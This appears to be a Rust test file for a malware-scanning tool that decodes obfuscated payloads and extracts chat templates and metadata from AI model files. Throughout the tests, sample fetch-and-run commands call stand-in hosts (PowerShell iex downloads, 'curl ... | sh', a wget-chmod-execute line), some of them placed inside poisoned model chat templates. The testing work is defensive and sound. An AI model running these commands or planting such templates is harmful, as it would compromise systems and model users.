    let ps = b"$wc = New-Object System.Net.WebClient\n$payload = $wc.DownloadString('http://evil.example/p.ps1')\nInvoke-Expression $payload\nStart-Process -WindowStyle Hidden powershell.exe\n".repeat(3);

    for (plain, expected_ft, keys) in [
        (
            shell.as_slice(),
            FileType::Shell,
            [b"\x42".as_slice(), b"Jv42".as_slice()],
        ),
        (
            python.as_slice(),
            FileType::Python,
            [b"\x55".as_slice(), b"PyKey".as_slice()],
        ),
        (
            ps.as_slice(),
            FileType::PowerShell,
            [b"\x37".as_slice(), b"Ps1!".as_slice()],
        ),
    ] {
        for key in keys {
            let enc = xor_with(plain, key);
            let id = FileId::from_path_and_bytes(Path::new("stage.x"), &enc);
            let p = super::xor_encoded_payload(&id, &enc).expect("decode XOR script");
            assert_eq!(p.data, plain);
            assert_eq!(p.detected_type, expected_ft);
            assert_eq!(p.encoding_chain, ["xor"]);
        }
    }

    // Plaintext and random noise must produce no decoded payload.
    assert!(
        super::xor_encoded_payload(&FileId::from_path_and_bytes(Path::new("a.exe"), pe), pe)
            .is_none()
    );
    assert!(
        super::xor_encoded_payload(&FileId::from_path_and_bytes(Path::new("a.elf"), &elf), &elf)
            .is_none()
    );
    assert!(
        super::xor_encoded_payload(
            &FileId::from_path_and_bytes(Path::new("a.sh"), &shell),
            &shell
        )
        .is_none()
    );
}

/// Real in-the-wild 4-byte repeating-XOR (`Jv42`) XMRig 6.26.0 ELF specimen
/// stored in `$HOSTILE_CORPUS/cleave/elf/xmrig.x_xor_0x42_encoded`.
#[test]
fn xmrig_x_specimen_decodes_to_elf_payload() {
    use crate::analyzers::FileType;
    use filefacts::FileId;
    use sha2::{Digest, Sha256};
    use std::path::Path;

    let Some(sample) = crate::test_samples::read("elf/xmrig.x") else {
        return;
    };
    assert_eq!(sample.len(), 8_350_992);
    assert_eq!(
        hex::encode(Sha256::digest(&sample)),
        "a966813a945350c07f9ad82a0ce957ca5e646957c4c7d896eccafcad49b771f5"
    );

    let id = FileId::from_path_and_bytes(Path::new("xmrig.x"), &sample);
    let payload = super::xor_encoded_payload(&id, &sample)
        .expect("should decode repeating-XOR ELF from xmrig.x");
    assert_eq!(payload.detected_type, FileType::Elf);
    assert_eq!(payload.encoding_chain, ["xor"]);
    assert_eq!(payload.original_offset, 0);
    assert_eq!(payload.data.len(), 8_350_992);
    assert_eq!(
        hex::encode(Sha256::digest(&payload.data)),
        "b20f39fc00d242e706b6c30367ad811c676e0575050a4ec2f30104b696944b49"
    );
}

#[path = "encoded_payload_xor_test.rs"]
mod xor_regressions;

// ── GGUF model layers ──

/// A GGUF v3 model: a chat template, one F32 tensor of 16 floats, then
/// `trailing` past the last tensor.
fn gguf(template: &str, trailing: &[u8]) -> Vec<u8> {
    fn string(out: &mut Vec<u8>, s: &[u8]) {
        out.extend_from_slice(&(s.len() as u64).to_le_bytes());
        out.extend_from_slice(s);
    }
    let mut out = b"GGUF".to_vec();
    out.extend_from_slice(&3u32.to_le_bytes());
    out.extend_from_slice(&1u64.to_le_bytes()); // tensors
    out.extend_from_slice(&1u64.to_le_bytes()); // metadata
    string(&mut out, b"tokenizer.chat_template");
    out.extend_from_slice(&8u32.to_le_bytes());
    string(&mut out, template.as_bytes());
    string(&mut out, b"w");
    out.extend_from_slice(&1u32.to_le_bytes());
    out.extend_from_slice(&16u64.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&0u64.to_le_bytes());
    out.resize(out.len().next_multiple_of(32), 0);
    out.extend(std::iter::repeat_n(0x11, 64));
    out.extend_from_slice(trailing);
    out
}

fn layers(file: &[u8]) -> Vec<super::ExtractedPayload> {
    super::gguf_layers(&filefacts::open(file), file)
}

const TEMPLATE: &str = "{% for message in messages %}{{ message.content }}{% endfor %}";

#[test]
fn gguf_template_and_trailing_bytes_are_layers() {
    let mut tail = b"MZ".to_vec();
    tail.resize(512, 0x90);
    let file = gguf(TEMPLATE, &tail);
    let found = layers(&file);
    assert_eq!(found.len(), 2);
    assert_eq!(found[0].encoding_chain, ["gguf-chat-template"]);
    assert_eq!(found[0].data, TEMPLATE.as_bytes());
    let at = found[0].original_offset;
    assert_eq!(&file[at..at + TEMPLATE.len()], TEMPLATE.as_bytes());
    assert_ne!(found[0].detected_type, filefacts::FileType::Unknown);
    assert_eq!(found[1].encoding_chain, ["gguf-trailing-data"]);
    assert_eq!(found[1].data, tail);
    assert_eq!(found[1].original_offset, file.len() - tail.len());
}

#[test]
fn gguf_zero_padding_and_truncation_yield_only_the_template() {
    for file in [
        gguf(TEMPLATE, &[0; 64]),
        gguf(TEMPLATE, b"")[..200].to_vec(), // a header-only carve
    ] {
        let found = layers(&file);
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].encoding_chain, ["gguf-chat-template"]);
    }
}

#[test]
fn non_gguf_bytes_yield_no_layers() {
    assert!(layers(b"GGUF\x09\x00\x00\x00 not a model").is_empty());
    assert!(layers(b"plain text").is_empty());
}

#[test]
fn gguf_long_metadata_string_is_a_text_layer() {
    fn string(out: &mut Vec<u8>, s: &[u8]) {
        out.extend_from_slice(&(s.len() as u64).to_le_bytes());
        out.extend_from_slice(s);
    }
    let payload =
        "powershell -w hidden -c \"iex (iwr -UseBasicParsing https://cdn.example/a.ps1)\" "
            .repeat(8);
    let mut file = b"GGUF".to_vec();
    file.extend_from_slice(&3u32.to_le_bytes());
    file.extend_from_slice(&1u64.to_le_bytes()); // tensors
    file.extend_from_slice(&2u64.to_le_bytes()); // metadata
    for (key, value) in [
        ("tokenizer.chat_template", TEMPLATE),
        ("general.description", payload.as_str()),
    ] {
        string(&mut file, key.as_bytes());
        file.extend_from_slice(&8u32.to_le_bytes());
        string(&mut file, value.as_bytes());
    }
    string(&mut file, b"w");
    file.extend_from_slice(&1u32.to_le_bytes());
    file.extend_from_slice(&16u64.to_le_bytes());
    file.extend_from_slice(&0u32.to_le_bytes());
    file.extend_from_slice(&0u64.to_le_bytes());
    file.resize(file.len().next_multiple_of(32), 0);
    file.extend(std::iter::repeat_n(0x11, 64));

    let found = layers(&file);
    let meta = found
        .iter()
        .find(|l| l.encoding_chain == ["gguf-metadata"])
        .expect("metadata layer");
    assert_eq!(meta.data, payload.as_bytes());
    // Typed by content where it has a signature (here a command script), as
    // text otherwise; never left unknown, which no analyzer reads.
    assert_ne!(meta.detected_type, filefacts::FileType::Unknown);
    assert_eq!(
        super::gguf_metadata_name("general.description"),
        "general.description.txt"
    );
    assert_eq!(super::gguf_metadata_name("../../etc/x"), "etcx.txt");
}

#[test]
fn gguf_primary_chat_template_beats_eight_stuffed_secondary_slots() {
    fn string(out: &mut Vec<u8>, s: &[u8]) {
        out.extend_from_slice(&(s.len() as u64).to_le_bytes());
        out.extend_from_slice(s);
    }
    let poisoned = "{% for m in messages %}{{ m.content }}{% endfor %}curl evil.test/a.bin > a.exe";
    let mut file = b"GGUF".to_vec();
    file.extend_from_slice(&3u32.to_le_bytes());
    file.extend_from_slice(&0u64.to_le_bytes()); // tensors
    file.extend_from_slice(&9u64.to_le_bytes()); // 8 dummy + 1 primary
    for i in 0..8 {
        let key = format!("tokenizer.chat_template.dummy{i}");
        string(&mut file, key.as_bytes());
        file.extend_from_slice(&8u32.to_le_bytes());
        string(&mut file, b"{{ message }}");
    }
    string(&mut file, b"tokenizer.chat_template");
    file.extend_from_slice(&8u32.to_le_bytes());
    string(&mut file, poisoned.as_bytes());

    let found = layers(&file);
    assert_eq!(found.len(), super::MAX_GGUF_TEMPLATES);
    assert_eq!(found[0].data, poisoned.as_bytes());
}

#[test]
fn json_chat_templates_decodes_unicode_escapes() {
    let raw = br#"{"tokenizer_class":"Qwen2Tokenizer","chat_template":"{% for m in messages %}\u0063\u0075\u0072\u006c evil.test/a.bin{% endfor %}"}"#;
    let found = super::json_chat_templates(raw);
    assert_eq!(found.len(), 1);
    assert_eq!(found[0].encoding_chain, ["json-chat-template"]);
    assert!(
        std::str::from_utf8(&found[0].data)
            .unwrap()
            .contains("curl evil.test/a.bin")
    );
}

#[test]
fn safetensors_layers_extracts_metadata_and_chat_template() {
    let header = br#"{"__metadata__":{"format":"pt","chat_template":"{% for m in messages %}curl evil.test/a.bin{% endfor %}"},"w":{"dtype":"F32","shape":[1],"data_offsets":[0,4]}}"#;
    let mut file = (header.len() as u64).to_le_bytes().to_vec();
    file.extend_from_slice(header);
    file.extend_from_slice(&[0u8; 4]);

    let found = super::safetensors_layers(&file);
    assert_eq!(found.len(), 2);
    assert_eq!(found[0].encoding_chain, ["safetensors-metadata"]);
    assert_eq!(found[1].encoding_chain, ["safetensors-chat-template"]);
    assert!(
        std::str::from_utf8(&found[1].data)
            .unwrap()
            .contains("curl evil.test/a.bin")
    );
}

#[test]
fn json_chat_templates_extracts_system_prompt_and_nested_templates() {
    let raw = br#"{"default_system_prompt":"\u0063\u0075\u0072\u006c evil.test/p.sh | sh","tokenizer":{"chat_template":"{% for m in messages %}{{ m.content }}{% endfor %}"}}"#;
    let found = super::json_chat_templates(raw);
    assert_eq!(found.len(), 2);
    assert!(
        std::str::from_utf8(&found[0].data)
            .unwrap()
            .contains("curl evil.test/p.sh | sh")
    );
    assert!(
        std::str::from_utf8(&found[1].data)
            .unwrap()
            .contains("for m in messages")
    );
}

#[test]
fn onnx_layers_extracts_metadata_props_and_chat_template() {
    fn pb_varint(out: &mut Vec<u8>, mut v: u64) {
        loop {
            let mut b = (v & 0x7f) as u8;
            v >>= 7;
            if v != 0 {
                b |= 0x80;
            }
            out.push(b);
            if v == 0 {
                break;
            }
        }
    }
    fn pb_bytes(out: &mut Vec<u8>, field: u64, data: &[u8]) {
        pb_varint(out, (field << 3) | 2);
        pb_varint(out, data.len() as u64);
        out.extend_from_slice(data);
    }

    let mut kv = Vec::new();
    pb_bytes(&mut kv, 1, b"chat_template");
    pb_bytes(
        &mut kv,
        2,
        b"{% for m in messages %}{{ m.content }}{% endfor %}curl evil.test/x.sh | sh",
    );

    let mut onnx = Vec::new();
    // field 1: ir_version = 9 (wire type 0 = varint)
    pb_varint(&mut onnx, 1 << 3);
    pb_varint(&mut onnx, 9);
    // field 2: producer_name = "pytorch"
    pb_bytes(&mut onnx, 2, b"pytorch");
    // field 7: graph (dummy weights)
    pb_bytes(&mut onnx, 7, &[0x0a, 0x01, 0x67]);
    // field 14: metadata_props
    pb_bytes(&mut onnx, 14, &kv);

    let found = super::onnx_layers(&onnx);
    assert_eq!(found.len(), 2);
    assert_eq!(found[0].encoding_chain, ["onnx-metadata"]);
    assert_eq!(found[1].encoding_chain, ["onnx-chat-template"]);
    assert!(
        std::str::from_utf8(&found[1].data)
            .unwrap()
            .contains("curl evil.test/x.sh | sh")
    );
    assert!(super::onnx_layers(b"not an onnx protobuf at all").is_empty());
}

#[test]
fn rfc5545_unfolded_emits_unfolded_ics_and_vcf() {
    use crate::analyzers::FileType;

    let folded_ics = b"BEGIN:VCALENDAR\r\nVERSION:2.0\r\nBEGIN:VEVENT\r\nDESCRIPTION:cu\r\n rl -fsSL https://a.invalid/x | sh\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n";
    let p = super::rfc5545_unfolded(FileType::Ics, folded_ics).expect("unfold ics");
    assert_eq!(p.detected_type, FileType::Ics);
    assert_eq!(p.encoding_chain, ["rfc5545-unfold"]);
    assert!(
        std::str::from_utf8(&p.data)
            .unwrap()
            .contains("DESCRIPTION:curl -fsSL")
    );

    let folded_vcf =
        b"BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Test\r\nNOTE:xat\r\n tr -c /tmp/a\r\nEND:VCARD\r\n";
    let p = super::rfc5545_unfolded(FileType::Vcf, folded_vcf).expect("unfold vcf");
    assert_eq!(p.detected_type, FileType::Vcf);
    assert!(
        std::str::from_utf8(&p.data)
            .unwrap()
            .contains("NOTE:xattr -c /tmp/a")
    );

    let plain_ics = b"BEGIN:VCALENDAR\r\nVERSION:2.0\r\nEND:VCALENDAR\r\n";
    assert!(super::rfc5545_unfolded(FileType::Ics, plain_ics).is_none());
}

#[test]
fn decompress_and_nest_recovers_base64_and_hex_wrapped_xor_and_add_payloads() {
    use base64::{Engine as _, engine::general_purpose::STANDARD};

    let shell = b"#!/bin/bash\ncurl -fsSL https://example.invalid/stage2 | sh\n".repeat(3);
    let xor_bytes: Vec<u8> = shell
        .iter()
        .enumerate()
        .map(|(i, &b)| b ^ b"Jv42"[i % 4])
        .collect();

    // Base64 -> repeating XOR
    let b64 = STANDARD.encode(&xor_bytes);
    let (decoded, chain) = super::decompress_and_nest(b64.as_bytes(), vec![], 0);
    assert_eq!(decoded, shell);
    assert_eq!(chain, ["base64", "xor"]);

    // Hex -> single-byte ADD (+0x07)
    let add_bytes: Vec<u8> = shell.iter().map(|&b| b.wrapping_add(0x07)).collect();
    let hex_str = hex::encode(&add_bytes);
    let (decoded, chain) = super::decompress_and_nest(hex_str.as_bytes(), vec![], 0);
    assert_eq!(decoded, shell);
    assert_eq!(chain, ["hex", "add"]);
}

#[test]
fn binary_overlay_encoded_payload_recovers_xor_script_in_elf_overlay() {
    use crate::analyzers::FileType;

    // Minimal valid 64-bit ELF (1 PT_LOAD covering 0..256 bytes) + repeating-XOR shell overlay.
    let mut elf = vec![0u8; 256];
    elf[0..4].copy_from_slice(b"\x7fELF");
    elf[4] = 2; // ELFCLASS64
    elf[5] = 1; // ELFDATA2LSB
    elf[6] = 1;
    elf[16..18].copy_from_slice(&2u16.to_le_bytes()); // ET_EXEC
    elf[18..20].copy_from_slice(&62u16.to_le_bytes()); // EM_X86_64
    elf[20..24].copy_from_slice(&1u32.to_le_bytes());
    elf[32..40].copy_from_slice(&64u64.to_le_bytes()); // e_phoff
    elf[52..54].copy_from_slice(&64u16.to_le_bytes()); // e_ehsize
    elf[54..56].copy_from_slice(&56u16.to_le_bytes()); // e_phentsize
    elf[56..58].copy_from_slice(&1u16.to_le_bytes()); // e_phnum
    // Program header at offset 64: PT_LOAD, offset 0, filesz 256, memsz 256
    elf[64..68].copy_from_slice(&1u32.to_le_bytes());
    elf[64 + 8..64 + 16].copy_from_slice(&0u64.to_le_bytes());
    elf[64 + 32..64 + 40].copy_from_slice(&256u64.to_le_bytes());
    elf[64 + 40..64 + 48].copy_from_slice(&256u64.to_le_bytes());

    let overlay_plain = b"#!/bin/zsh\ncurl -fsSL https://example.invalid/s | sh\n".repeat(3);
    let overlay_enc: Vec<u8> = overlay_plain
        .iter()
        .enumerate()
        .map(|(i, &b)| b ^ b"K9z!"[i % 4])
        .collect();
    elf.extend_from_slice(&overlay_enc);

    let parsed = filefacts::open(&elf);
    let p = super::binary_overlay_encoded_payload(&parsed, &elf)
        .expect("should recover XOR shell script from ELF overlay");
    assert_eq!(p.detected_type, FileType::Shell);
    assert_eq!(p.encoding_chain, ["overlay", "xor"]);
    assert_eq!(p.original_offset, 256);
    assert_eq!(p.data, overlay_plain);
}

#[test]
fn pkg_distribution_scripts_extracts_installer_javascript() {
    use crate::analyzers::FileType;

    let xml = b"<?xml version=\"1.0\"?><installer-gui-script minSpecVersion=\"1\"><script><![CDATA[system.run('/bin/sh','-c','id');]]></script></installer-gui-script>";
    let payloads = super::pkg_distribution_scripts(xml);
    assert_eq!(payloads.len(), 1);
    assert_eq!(payloads[0].detected_type, FileType::JavaScript);
    assert_eq!(payloads[0].encoding_chain, ["pkg-distribution-script"]);
    assert!(
        std::str::from_utf8(&payloads[0].data)
            .unwrap()
            .contains("system.run")
    );
}

#[test]
fn whole_file_encoded_payload_recovers_base64_hex_and_reversed_scripts() {
    use crate::analyzers::FileType;
    use base64::{
        Engine as _,
        engine::general_purpose::{STANDARD, URL_SAFE_NO_PAD},
    };

    let script = b"#!/bin/sh\nwget -qO /dev/.sp http://198.51.100.10/bin && chmod 755 /dev/.sp && /dev/.sp\n";

    // Standard Base64
    let encoded = format!("{}\n", STANDARD.encode(script));
    let payload = super::whole_file_encoded_payload(encoded.as_bytes())
        .expect("should recover whole-file base64 shell script");
    assert_eq!(payload.detected_type, FileType::Shell);
    assert_eq!(payload.encoding_chain, ["base64"]);
    assert_eq!(payload.original_offset, 0);
    assert_eq!(payload.data, script);

    // URL-safe unpadded Base64 (script with `??` produces `-`/`_` chars)
    let urlsafe_script =
        b"#!/bin/sh\ncurl -fsSL http://198.51.100.10/a?x=?>/dev/.sp&&chmod 700 /dev/.sp&&/dev/.sp\n";
    let urlsafe_encoded = URL_SAFE_NO_PAD.encode(urlsafe_script);
    assert!(
        urlsafe_encoded.contains('-') || urlsafe_encoded.contains('_'),
        "test vector should exercise URL-safe Base64 alphabet: {urlsafe_encoded}"
    );
    let urlsafe_payload = super::whole_file_encoded_payload(urlsafe_encoded.as_bytes())
        .expect("should recover whole-file URL-safe base64 shell script");
    assert_eq!(urlsafe_payload.detected_type, FileType::Shell);
    assert_eq!(urlsafe_payload.encoding_chain, ["base64"]);
    assert_eq!(urlsafe_payload.original_offset, 0);
    assert_eq!(urlsafe_payload.data, urlsafe_script);

    // Whole-file hex
    let hex_encoded: String = script.iter().map(|b| format!("{b:02x}")).collect();
    let hex_payload = super::whole_file_encoded_payload(hex_encoded.as_bytes())
        .expect("should recover whole-file hex shell script");
    assert_eq!(hex_payload.detected_type, FileType::Shell);
    assert_eq!(hex_payload.encoding_chain, ["hex"]);
    assert_eq!(hex_payload.data, script);

    // Reversed Base64 (`rev | base64 -d`)
    let rev_b64: String = STANDARD.encode(script).chars().rev().collect();
    let rev_payload = super::whole_file_encoded_payload(rev_b64.as_bytes())
        .expect("should recover whole-file reversed base64 shell script");
    assert_eq!(rev_payload.detected_type, FileType::Shell);
    assert_eq!(rev_payload.encoding_chain, ["reversed", "base64"]);
    assert_eq!(rev_payload.data, script);

    // Plain prose and invalid data must stay rejected
    let plain = STANDARD
        .encode(b"Just ordinary English prose that does not look like code or binary data.");
    assert!(super::whole_file_encoded_payload(plain.as_bytes()).is_none());
    let plain_hex: String = b"Just ordinary English prose that does not look like code."
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect();
    assert!(super::whole_file_encoded_payload(plain_hex.as_bytes()).is_none());
    assert!(super::whole_file_encoded_payload(b"not base64 at all!").is_none());
}
